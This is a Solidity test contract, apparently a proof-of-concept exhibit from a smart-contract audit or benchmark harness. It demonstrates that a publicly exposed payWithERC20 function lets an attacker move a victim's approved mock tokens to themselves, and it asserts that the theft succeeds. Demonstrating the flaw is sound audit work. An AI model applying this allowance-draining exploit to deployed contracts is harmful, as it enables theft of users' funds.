// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_406_L05_r1 is ExhibitHarness {
    address internal victim = address(0xBEEF);
    address internal attacker = address(0xCAFE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Admin configures payment token and cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim holds tokens and approves the protocol (normal setup)
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        uint256 beforeBal = mockToken.balanceOf(attacker);

        // Attacker calls the publicly exposed payWithERC20 directly
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 1000e18, victim, attacker);

        uint256 afterBal = mockToken.balanceOf(attacker);
        assertGt(afterBal, beforeBal, "attacker did not steal victim tokens");
    }
}
